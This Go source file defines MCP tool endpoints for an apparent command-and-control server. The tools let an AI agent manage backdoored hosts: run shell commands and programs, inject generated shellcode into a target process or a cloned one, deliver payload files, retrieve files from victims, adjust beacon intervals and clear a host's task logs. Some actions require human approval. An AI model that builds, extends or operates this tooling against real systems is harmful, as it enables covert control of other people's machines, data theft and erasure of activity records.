package api

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/url"
	"path/filepath"
	"strconv"
	"strings"

	"xuantong/internal/master/mcp"
	"xuantong/internal/master/registry"
	"xuantong/sdk/workersdk"
)

// taskIDNote 是旧节点（不回传任务标识）时的降级说明。
const taskIDNote = "当前监听器节点未回传任务标识（旧节点），请改用 host.tasklog 查询任务结果。"

// hostMcpTools 返回主机类 MCP 工具。
//
// 任务类工具（cmd/dir/file/proc/inject）的响应统一携带 task_id：调用方拿到标识后
// 用 host.task.get 精确取回结果，不再按时间猜「最新一条」。
func (h *Handler) hostMcpTools() []*mcp.Op {
	return []*mcp.Op{
		{
			ID: "host.list", Title: "列出受控主机",
			Description: "列出监听器节点上的受控主机（服务端分页）。可指定 worker 节点名，缺省取最早添加的监听器节点；" +
				"可按关键字（IP / 主机名 / 账户 / 备注）与在线状态过滤。响应给出当前页与统计条数（total 命中数、all 台主机数、online / offline 台数）。",
			Category: "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"worker":    strProp("监听器节点名；缺省取最早添加的监听器节点"),
				"page":      intProp("页码（从 1 起，缺省 1）"),
				"page_size": intProp("每页条数（缺省 20，上限 200）"),
				"keyword":   strProp("关键字：模糊匹配本地 IP、出口 IP、主机名、运行账户与备注"),
				"status":    enumProp("在线状态过滤；缺省不过滤", "online", "offline"),
			}),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				q := url.Values{}
				if name := argString(args, "worker"); name != "" {
					q.Set("worker", name)
				}
				if v := argInt(args, "page"); v > 0 {
					q.Set("page", strconv.FormatInt(v, 10))
				}
				if v := argInt(args, "page_size"); v > 0 {
					q.Set("page_size", strconv.FormatInt(v, 10))
				}
				if v := argString(args, "keyword"); v != "" {
					q.Set("keyword", v)
				}
				if v := argString(args, "status"); v != "" {
					q.Set("status", v)
				}
				return h.callInternalFields(caller, h.HostList, "/api/v1/c2/gethostinfo", q, nil,
					"total", "all", "online", "offline", "page", "page_size")
			},
		},
		{
			ID: "host.detail", Title: "查询单台主机详情",
			Description: "按主机标识返回主机信息与后门能力。只读操作。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.HostByID, "/api/v1/c2/gethostinfobyid", nil, map[string]interface{}{
					"id": argString(args, "host_id"),
				})
			},
		},
		{
			ID: "host.cmd", Title: "在受控主机执行 shell 命令",
			Description: "下发 shell 命令（等价于后门指令 `shell <command>`）并立即返回任务标识；结果用 host.task.get 按标识取回。执行以被控主机当前账户权限为准。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"command": {Type: "string", Description: "shell 命令串（不要带 shell 前缀）"},
			}, "host_id", "command"),
			RiskCheck: func(args mcp.Args) (bool, string, error) {
				return commandRiskCheck(argString(args, "command"))
			},
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.ExecCommand, "/api/v1/c2/cmd", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "cmd": "shell " + argString(args, "command"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.command", Title: "执行主机后门指令",
			Description: "把整行后门指令交给监听器解析并执行：`shell <命令>`、`execute <路径> [参数...]`、`help` 或监听器扩展指令。" +
				"任务类指令返回 task_id / task_type；help 或本地输出直接返回 output 且不产生任务。首词不是 shell/execute 的自定义指令不套 shell 危险模式。",
			Category: "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"command": {Type: "string", Description: "整行后门指令（首词必须是 shell / execute / help 或监听器扩展指令）"},
			}, "host_id", "command"),
			RiskCheck: func(args mcp.Args) (bool, string, error) {
				return hostCommandRiskCheck(argString(args, "command"))
			},
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.ExecCommand, "/api/v1/c2/cmd", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "cmd": argString(args, "command"),
				}, "task_id", "output", "queued", "type")
				if err != nil {
					return nil, err
				}
				out := map[string]interface{}{"queued": res["queued"]}
				if v, ok := res["task_id"]; ok {
					out["task_id"] = v
				}
				if v, ok := res["type"]; ok {
					out["task_type"] = v
				}
				if v, ok := res["output"]; ok {
					out["output"] = v
				}
				return out, nil
			},
		},
		{
			ID: "host.command.help", Title: "列出主机后门指令",
			Description: "返回当前监听器支持的主机后门指令列表（shell / execute / help / 扩展指令）；只读，不产生任务、不创建审批记录。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.ExecCommand, "/api/v1/c2/cmd", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "cmd": "help",
				}, "output")
				if err != nil {
					return nil, err
				}
				return map[string]interface{}{"output": res["output"]}, nil
			},
		},
		{
			ID: "host.dir.list", Title: "列出主机目录",
			Description: "列出主机目录；fresh=true 时强制下发一次列举任务并返回任务标识，否则优先返回节点缓存。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"path":    {Type: "string", Description: "目录路径"},
				"fresh":   {Type: "boolean", Description: "是否强制刷新（有缓存也下发列举任务）"},
			}, "host_id", "path"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				body := map[string]interface{}{
					"id": argString(args, "host_id"), "path": argString(args, "path"), "isupdate": "",
				}
				fresh := argBool(args, "fresh")
				if fresh {
					body["isupdate"] = "true"
				}
				res, err := h.callInternalFields(caller, h.FileList, "/api/v1/c2/getfilelist", nil, body, "task_id")
				if err != nil {
					return nil, err
				}
				// 只有真的下发了列举任务才需要任务标识：
				// 命中缓存时响应带目录内容（data 非空），不算下发任务。
				issued := fresh
				if !issued {
					_, hasData := res["data"]
					issued = !hasData
				}
				return taskResultIssued(res, issued), nil
			},
		},
		{
			ID: "host.file.delete", Title: "删除主机文件",
			Description: "下发删除文件任务（0xA7）。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"path":    {Type: "string", Description: "要删除的文件绝对路径"},
			}, "host_id", "path"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.DelFileOnHost, "/api/v1/c2/delfileonhost", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "target_path": argString(args, "path"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.proc.list", Title: "查看主机进程列表",
			Description: "读取最近一次进程快照；fresh=true 时下发 0xA2 刷新并返回基线与任务标识。只读操作。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"fresh":   {Type: "boolean", Description: "是否强制刷新"},
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				fresh := argBool(args, "fresh")
				refresh := "false"
				if fresh {
					refresh = "true"
				}
				res, err := h.callInternalFields(caller, h.GetProcess, "/api/v1/c2/getproc", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "fresh": refresh,
				}, "format", "process_json", "process_at", "task_id")
				if err != nil {
					return nil, err
				}
				// 只读快照没有下发任务，不带任务标识与降级说明。
				return taskResultIssued(res, fresh), nil
			},
		},
		{
			ID: "host.proc.kill", Title: "终止主机进程",
			Description: "终止指定进程（0xAA）。后门自身与系统关键 PID 被禁止。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"pid":     {Type: "integer", Description: "进程 PID"},
			}, "host_id", "pid"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.KillProcess, "/api/v1/c2/killproc", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "pid": strconv.FormatInt(argInt(args, "pid"), 10),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.plugin.list", Title: "列出主机运行中的插件",
			Description: "列出指定主机上运行中的插件（0xAB list）：编号、类型、入口或执行方式、启动时间、阶段与已收输出字节数。要求后门具备 plugin_ctl_v1；结果为任务输出，用 host.tasklog / host.task.get 按 task_id 读取。只读操作。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.HostPluginList, "/api/v1/c2/plugin/list", nil, map[string]interface{}{
					"id": argString(args, "host_id"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.plugin.kill", Title: "终止主机运行中的插件",
			Description: "终止指定主机上指定编号的运行中插件（0xAB kill）。插件不设固定执行时限，长跑插件由操作员治理；终止可能使插件遗留在途线程。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
				"plugin":  intProp("要终止的插件编号（0xAB list 的 id）"),
			}, "host_id", "plugin"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.HostPluginKill, "/api/v1/c2/plugin/kill", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "plugin": strconv.FormatInt(argInt(args, "plugin"), 10),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.inject", Title: "向主机进程注入 Shellcode",
			Description: "向在线 Windows x64 主机的指定 PID 进程内注入现场生成的 Shellcode（0xB4），不新建进程。需指定文件管理节点作为载荷落点。高风险，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":    strProp("主机标识"),
				"pid":        intProp("目标进程 PID"),
				"fileworker": strProp("文件管理节点名（本次载荷的落点）"),
			}, "host_id", "pid", "fileworker"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.InjectShellcode, "/api/v1/c2/inject", nil, map[string]interface{}{
					"id":         argString(args, "host_id"),
					"pid":        strconv.FormatInt(argInt(args, "pid"), 10),
					"fileworker": argString(args, "fileworker"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.tasklog", Title: "查询主机任务日志",
			Description: "返回主机最近的任务记录（时间、操作人、动作、脱敏摘要与结果）。可按任务标识或任务类型过滤；结果多时用 offset/limit 翻页。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"task_id": {Type: "string", Description: "任务标识（精确过滤，可空）"},
				"type":    {Type: "string", Description: "任务类型码（如 0xA1，可空）"},
				"offset":  {Type: "integer", Description: "分页偏移（按条计，缺省 0）"},
				"limit":   {Type: "integer", Description: "每页条数（缺省 50）"},
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternal(caller, h.TaskLog, "/api/v1/c2/gettasklog", nil, map[string]interface{}{
					"id":      argString(args, "host_id"),
					"task_id": argString(args, "task_id"),
					"type":    argString(args, "type"),
				})
				if err != nil {
					return nil, err
				}
				return paginateDataList(res, int(argInt(args, "offset")),
					int(argIntDefault(args, "limit", 50)), pagedArgs(args)), nil
			},
		},
		{
			ID: "host.task.get", Title: "按任务标识查询任务",
			Description: "按任务标识精确返回该任务的状态、类型、摘要与结果；跨主机或未知标识返回未找到。结果文本可用 offset/limit 分片。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
				"task_id": {Type: "string", Description: "任务标识（任务类工具返回的 task_id）"},
				"offset":  {Type: "integer", Description: "结果文本分片偏移（按字符计）"},
				"limit":   {Type: "integer", Description: "结果文本分片长度（按字符计，缺省返回全文）"},
			}, "host_id", "task_id"),
			Executor: h.mcpGetTask,
		},
		{
			ID: "host.remove", Title: "移除受控主机",
			Description: "从监听器节点删除该主机的台账与会话。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": {Type: "string", Description: "主机标识"},
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.HostRemove, "/api/v1/c2/hostremove", nil, map[string]interface{}{
					"id": argString(args, "host_id"),
				})
			},
		},
		{
			ID: "host.file.upload", Title: "投递文件到主机",
			Description: "把 Base64 文件先上传到文件节点的 file 分区并登记，再向主机下发投递任务（0xA5）。受 4 MiB 请求体限制，适合小文件。",
			Category:    "文件管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			// 投递要往文件节点的 file 分区直传字节，worker 侧按 capabilities
			// 独立复核 file:op，工具层同步要求该权限点。
			ExtraPerms:    []string{PermFileOp},
			RequiredKinds: []string{registry.KindListener, registry.KindFile},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":        {Type: "string", Description: "主机标识"},
				"file_node":      {Type: "string", Description: "文件管理节点名（缺省取最早添加）"},
				"filename":       {Type: "string", Description: "落地文件名"},
				"target_dir":     {Type: "string", Description: "目标目录"},
				"content_base64": {Type: "string", Description: "文件内容的 Base64"},
			}, "host_id", "filename", "target_dir", "content_base64"),
			Executor: h.mcpUploadToHost,
		},
		{
			ID: "host.file.download", Title: "从主机回传文件",
			Description: "下发回传任务（0xA6）；完成后可在 file.sync.list 查询。",
			Category:    "文件管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener, registry.KindFile},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":   {Type: "string", Description: "主机标识"},
				"file_node": {Type: "string", Description: "文件管理节点名（缺省取最早添加）"},
				"path":      {Type: "string", Description: "主机上的文件绝对路径"},
			}, "host_id", "path"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.DownFileOnHost, "/api/v1/c2/downfileonhost",
					fileQueryOf(argString(args, "file_node")), map[string]interface{}{
						"id": argString(args, "host_id"), "target_path": argString(args, "path"),
					}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.exit", Title: "强制主机下线",
			Description: "下发退出任务（0x001），后门进程退出、主机离线；重新上线需重新投放载荷。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.HostExit, "/api/v1/c2/hostexit", nil, map[string]interface{}{
					"id": argString(args, "host_id"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.remark", Title: "设置主机备注",
			Description: "设置主机的备注，写入监听器节点主机库并记入该主机任务日志。备注不能为空；只改备注，不影响会话。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
				"remark":  strProp("备注内容（不能为空）"),
			}, "host_id", "remark"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				remark := argString(args, "remark")
				if remark == "" {
					return nil, fmt.Errorf("remark 不能为空")
				}
				return h.callInternal(caller, h.HostRemark, "/api/v1/c2/setremark", nil, map[string]interface{}{
					"id": argString(args, "host_id"), "remark": remark,
				})
			},
		},
		{
			ID: "host.settime", Title: "修改主机心跳间隔",
			Description: "修改在线主机的后门心跳间隔（0x002），单位秒；小于 1 秒按 1 秒处理。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
				"seconds": intProp("新的心跳间隔（秒）"),
			}, "host_id", "seconds"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.HostSetTime, "/api/v1/c2/settime", nil, map[string]interface{}{
					"id":   argString(args, "host_id"),
					"time": strconv.FormatInt(argInt(args, "seconds"), 10),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.clone", Title: "克隆主机进程",
			Description: "以在线 Windows x64 主机上指定 PID 的映像克隆出新进程，并向新进程注入现场生成的 Shellcode（0xA3）。需指定文件管理节点作为载荷落点。高风险，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":    strProp("主机标识"),
				"pid":        intProp("克隆模板的来源进程 PID"),
				"fileworker": strProp("文件管理节点名（本次载荷的落点）"),
			}, "host_id", "pid", "fileworker"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.CloneProcess, "/api/v1/c2/clone", nil, map[string]interface{}{
					"id":         argString(args, "host_id"),
					"pid":        strconv.FormatInt(argInt(args, "pid"), 10),
					"fileworker": argString(args, "fileworker"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.exec", Title: "在主机执行程序",
			Description: "在在线主机上直接拉起可执行文件（0xB2），可带命令行参数；与 host.cmd 的 shell 执行不同。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
				"path":    strProp("主机上的可执行文件路径"),
				"args":    strProp("命令行参数（可空）"),
			}, "host_id", "path"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.ExecFile, "/api/v1/c2/executefile", nil, map[string]interface{}{
					"id":       argString(args, "host_id"),
					"filepath": argString(args, "path"),
					"parm":     argString(args, "args"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.file.zip", Title: "压缩主机文件或目录",
			Description: "把主机上的文件或目录压缩为 zip（0xA9）；save_name 是压缩包文件名。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":     strProp("主机标识"),
				"target_path": strProp("要压缩的路径"),
				"save_name":   strProp("压缩包文件名"),
			}, "host_id", "target_path", "save_name"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				saveName := filepath.Base(argString(args, "save_name"))
				if saveName == "" || saveName == "." {
					return nil, fmt.Errorf("save_name 不能为空")
				}
				res, err := h.callInternalFields(caller, h.FileZip, "/api/v1/c2/zipfile", nil, map[string]interface{}{
					"id":          argString(args, "host_id"),
					"target_path": argString(args, "target_path"),
					"save_name":   saveName,
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.dir.create", Title: "在主机创建目录",
			Description: "在在线主机上创建目录（0xB1）。os_type 用于按目标系统拼接路径（缺省按 Linux 规则）。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":     strProp("主机标识"),
				"target_path": strProp("父目录路径"),
				"dir_name":    strProp("目录名"),
				"os_type":     enumProp("目标系统（可空）", "windows", "linux"),
			}, "host_id", "target_path", "dir_name"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.CreateDir, "/api/v1/c2/createdir", nil, map[string]interface{}{
					"id":          argString(args, "host_id"),
					"target_path": argString(args, "target_path"),
					"dir_name":    argString(args, "dir_name"),
					"os_type":     argString(args, "os_type"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.file.rename", Title: "重命名主机文件",
			Description: "重命名在线主机上的文件（0xB0）。os_type 用于按目标系统拼接路径（缺省按 Linux 规则）。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id":     strProp("主机标识"),
				"target_path": strProp("原文件路径"),
				"new_name":    strProp("新文件名"),
				"os_type":     enumProp("目标系统（可空）", "windows", "linux"),
			}, "host_id", "target_path", "new_name"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				res, err := h.callInternalFields(caller, h.FileRename, "/api/v1/c2/renamefile", nil, map[string]interface{}{
					"id":          argString(args, "host_id"),
					"target_path": argString(args, "target_path"),
					"new_name":    argString(args, "new_name"),
					"os_type":     argString(args, "os_type"),
				}, "task_id")
				if err != nil {
					return nil, err
				}
				return taskResult(res), nil
			},
		},
		{
			ID: "host.tasklog.clear", Title: "清空主机任务日志",
			Description: "清空主机的全部任务执行日志（不影响全局执行日志）。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"host_id": strProp("主机标识"),
			}, "host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.ClearTaskLog, "/api/v1/c2/cleartasklog", nil, map[string]interface{}{
					"id": argString(args, "host_id"),
				})
			},
		},
	}
}

// taskResult 归一化任务类工具的响应：补上任务标识；旧节点不回传时给出降级说明。
func taskResult(res map[string]interface{}) map[string]interface{} {
	return taskResultIssued(res, true)
}

// taskResultIssued 在「本次确实下发了任务」时归一化响应。
//
// 只读命中缓存的场景不该带降级说明——那里根本没有任务下发，
// 说「旧节点未回传任务标识」会误导调用方去查任务日志。
func taskResultIssued(res map[string]interface{}, issued bool) map[string]interface{} {
	if res == nil || !issued {
		return res
	}
	if id, _ := res["task_id"].(string); id != "" {
		return res
	}
	res["task_id"] = ""
	res["note"] = taskIDNote
	return res
}

// pagedArgs 判断调用方是否显式传了分页参数（未传时保持既有响应形状）。
func pagedArgs(args mcp.Args) bool {
	return argInt(args, "offset") > 0 || argInt(args, "limit") > 0
}

// mcpGetTask 按任务标识精确取回一条任务记录。
//
// 任务标识来自任务类工具的响应；跨主机或未知标识一律返回未找到，
// 不回退为「最新一条」。
func (h *Handler) mcpGetTask(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
	hostID := argString(args, "host_id")
	taskID := argString(args, "task_id")
	if hostID == "" || taskID == "" {
		return nil, fmt.Errorf("host_id 与 task_id 均为必填")
	}
	res, err := h.callInternal(caller, h.TaskLog, "/api/v1/c2/gettasklog", nil, map[string]interface{}{
		"id": hostID, "task_id": taskID,
	})
	if err != nil {
		return nil, err
	}
	list, ok := dataListOf(res)
	if !ok {
		return nil, fmt.Errorf("未找到任务 %s（主机 %s）", taskID, hostID)
	}
	for _, item := range list {
		var rec struct {
			Id          string `json:"id"`
			Username    string `json:"username"`
			Type        string `json:"type"`
			Action      string `json:"action"`
			Summary     string `json:"summary"`
			TaskContent string `json:"task_content"`
			Result      string `json:"result"`
			TaskTime    int64  `json:"task_time"`
		}
		if err := json.Unmarshal(item, &rec); err != nil {
			continue
		}
		if rec.Id != taskID {
			continue
		}
		offset := int(argInt(args, "offset"))
		limit := int(argInt(args, "limit"))
		text, next, truncated := paginateText(rec.Result, offset, limit)
		out := map[string]interface{}{
			"task_id":      rec.Id,
			"host_id":      hostID,
			"type":         rec.Type,
			"action":       rec.Action,
			"summary":      rec.Summary,
			"username":     rec.Username,
			"task_time":    rec.TaskTime,
			"task_content": rec.TaskContent,
			"result":       text,
		}
		if offset > 0 || limit > 0 {
			out["next_offset"] = next
			out["truncated"] = truncated
		}
		return out, nil
	}
	return nil, fmt.Errorf("未找到任务 %s（主机 %s）", taskID, hostID)
}

// mcpUploadToHost 把文件投放到受控主机：先直传并登记 file 对象，再下发 0xA5。
//
// 两步分离：上传登记失败不留孤儿对象；任务下发失败保留文件记录，
// 对象 key 随失败原因回带，可改用 host.file.dispatch 重新投递。
func (h *Handler) mcpUploadToHost(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
	hostID := argString(args, "host_id")
	filename, err := hostFileName(argString(args, "filename"))
	if err != nil {
		return nil, fmt.Errorf("filename 无效：%w", err)
	}
	targetDir := argString(args, "target_dir")
	content := argString(args, "content_base64")
	if hostID == "" || targetDir == "" || content == "" {
		return nil, fmt.Errorf("host_id、target_dir 与 content_base64 均为必填")
	}
	data, err := base64.StdEncoding.DecodeString(content)
	if err != nil {
		return nil, fmt.Errorf("content_base64 不是合法的 Base64")
	}
	if len(data) > maxInlineFileBytes {
		return nil, fmt.Errorf("文件内容超过 3 MiB（受 MCP 4 MiB 请求体限制）")
	}
	fileNode := argString(args, "file_node")
	key, err := h.storeFileObject(ctx, caller, fileNode, filename, data)
	if err != nil {
		return nil, err
	}
	return h.dispatchFileToHost(caller, fileNode, key, hostID, targetDir, filename)
}

// hostCommandRiskCheck 按「首词」决定是否套用 shell 危险命令模式。
//
// shell / execute 的载荷交给既有分类器；help 与监听器自定义指令不套 shell
// 正则——自定义指令的语义只有监听器实现者知道，节点本身已是全权受信方。
func hostCommandRiskCheck(line string) (bool, string, error) {
	fields := strings.Fields(line)
	if len(fields) == 0 {
		return false, "", nil
	}
	switch strings.ToLower(fields[0]) {
	case workersdk.HostCmdShell, workersdk.HostCmdExecute:
		payload := strings.TrimSpace(line[len(fields[0]):])
		return commandRiskCheck(payload)
	default:
		return false, "", nil
	}
}
